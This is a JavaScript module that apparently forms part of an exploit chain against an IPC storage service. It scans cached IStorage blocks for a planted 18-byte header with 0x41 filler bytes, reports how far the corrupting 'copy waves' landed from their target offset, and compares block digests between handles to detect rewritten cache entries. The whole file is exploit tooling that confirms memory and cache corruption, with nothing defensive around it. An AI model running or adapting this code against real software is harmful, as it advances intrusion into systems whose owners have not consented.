import coreRuntime from "../runtime.mjs";
import {readHexBytes} from "./util.mjs";

const {allocPage, ipcStorageRead} = coreRuntime;

// ----- Cache-alias prefix hunt -----

/*
 * The copy waves write an 18-byte header at MARKER_OFFSET plus a multiple of the
 * descriptor stride. The readback compares the first 16 bytes of each block, so a header
 * that lands one descriptor away reads back as `original` with every descriptor intact:
 * the copy is installed, the readback just never looks at the byte it changed. Reading
 * whole blocks through the same handle is the only local way to recover where it landed
 * without knowing the array address.
 */
const PREFIX_BYTES = 18;
const PREFIX_FILLER_OFFSET = 8;
const PREFIX_HEAD = 0x01400000n;            // bytes 0 to 7: 00 00 40 01 00 00 00 00
const PREFIX_FILLER = 0x4141414141414141n;  // bytes 8 to 15: eight 0x41
const PREFIX_FLAG_OFFSET = 16;
const PREFIX_NUL_OFFSET = 17;
const MARKER_DESCRIPTOR_STRIDE = 0x90;
const SCAN_STRIDE = 8;
const DIGEST_MASK = 0xFFFFFFFFFFFFFFFFn;

/**
 * Hunt the copy header inside the blocks the alias readback covers.
 *
 * A hit returns the block and the byte offset inside it, the signed distance to
 * `MARKER_OFFSET`, and the same distance in descriptor slots when it divides evenly.
 * A miss returns the number of blocks actually scanned, so an absent prefix is a
 * measurement over a known window rather than a silence.
 *
 * @param {object} input Candidate handle, config, block count and optional scan stride.
 * @param {number} input.blocks Blocks to read, starting at the alias offset.
 * @param {number} input.candidateHandle Candidate IStorage handle.
 * @param {object} input.config Runtime config; supplies ALIAS_OFFSET, CONTROL_SIZE and MARKER_OFFSET.
 * @param {number} [input.stride] Byte step between comparisons; defaults to 8.
 * @returns {object} `{found, reason, block, blocks, scanned, offset, delta, descriptors, bytes, digests, error}`.
 *
 * Every scanned block also folds its stride words into one 64-bit digest. Two handles over the
 * same content storage return identical bytes when untouched, so comparing digests block by
 * block detects a rewritten entry even when the 18-byte signature sits outside the read window.
 */
export function findCacheAliasPrefix({blocks, candidateHandle, config, stride}) {
    const blockCount = Number.isInteger(blocks) && blocks > 0 ? blocks : 1;
    const step = Number.isInteger(stride) && stride >= SCAN_STRIDE ? stride : SCAN_STRIDE;
    const buffer = allocPage(config.CONTROL_SIZE);
    const digests = [];
    let scanned = 0;

    for (let block = 0; block < blockCount; block++) {
        const storageOffset = config.ALIAS_OFFSET + block * config.CONTROL_SIZE;
        const read = ipcStorageRead(candidateHandle, storageOffset, config.CONTROL_SIZE, buffer);

        if (!read || read.error !== 0) {
            return {found: false, reason: "read-failed", block, blocks: blockCount, scanned, digests,
                error: read?.error ?? null};
        }

        scanned++;

        const scan = scanBlockForPrefix(buffer, config.CONTROL_SIZE, step);
        digests.push(scan.digest);

        if (scan.at !== null) {
            const delta = scan.at - config.MARKER_OFFSET;
            const aligned = delta % MARKER_DESCRIPTOR_STRIDE === 0;

            return {found: true, reason: "found", block, blocks: blockCount, scanned,
                offset: scan.at, delta, descriptors: aligned ? delta / MARKER_DESCRIPTOR_STRIDE : null,
                bytes: readHexBytes(buffer + BigInt(scan.at), PREFIX_BYTES), digests};
        }
    }

    return {found: false, reason: "absent", block: null, blocks: blockCount, scanned, digests};
}

/**
 * Compare the header's three parts at every stride-aligned offset of one block, folding every
 * stride word into a running digest while walking. The head word alone is not distinctive, so a
 * candidate only counts once its filler and its trailing flag and NUL also match. The walk
 * continues after a hit because the digest has to cover the whole block: two handles over the
 * same storage fold identically unless one read was served from a rewritten entry.
 */
function scanBlockForPrefix(buffer, length, step) {
    let digest = 0n;
    let at = null;

    for (let offset = 0; offset + PREFIX_BYTES <= length; offset += step) {
        const word = read64(buffer + BigInt(offset));
        digest = (digest + word) & DIGEST_MASK;

        if (at !== null || word !== PREFIX_HEAD) {
            continue;
        }

        if (read64(buffer + BigInt(offset + PREFIX_FILLER_OFFSET)) !== PREFIX_FILLER) {
            continue;
        }

        if (Number(read8(buffer + BigInt(offset + PREFIX_FLAG_OFFSET))) !== 0x01 ||
            Number(read8(buffer + BigInt(offset + PREFIX_NUL_OFFSET))) !== 0x00) {
            continue;
        }

        at = offset;
    }

    return {at, digest};
}

/**
 * First block where two probe results read different bytes, or how many blocks matched when
 * none did. The probes must come from handles over the same content storage: untouched entries
 * return identical file bytes, so any divergence means one read was served from a rewritten
 * entry - the differential hunts the effect of a rewrite, not the 18-byte signature.
 *
 * @param {object} probeA First probe result, carrying `digests`.
 * @param {object} probeB Second probe result, carrying `digests`.
 * @param {number} [blockLimit] Compare at most this many blocks; the default compares all shared blocks.
 * @returns {object} `{compared, mismatchBlock}`, `mismatchBlock` null when every compared block matched.
 */
export function firstDigestMismatch(probeA, probeB, blockLimit) {
    const digestsA = Array.isArray(probeA?.digests) ? probeA.digests : [];
    const digestsB = Array.isArray(probeB?.digests) ? probeB.digests : [];
    const limit = Number.isInteger(blockLimit) && blockLimit > 0 ? blockLimit : Infinity;
    const compared = Math.min(digestsA.length, digestsB.length, limit);

    for (let block = 0; block < compared; block++) {
        if (digestsA[block] !== digestsB[block]) {
            return {compared, mismatchBlock: block};
        }
    }

    return {compared, mismatchBlock: null};
}
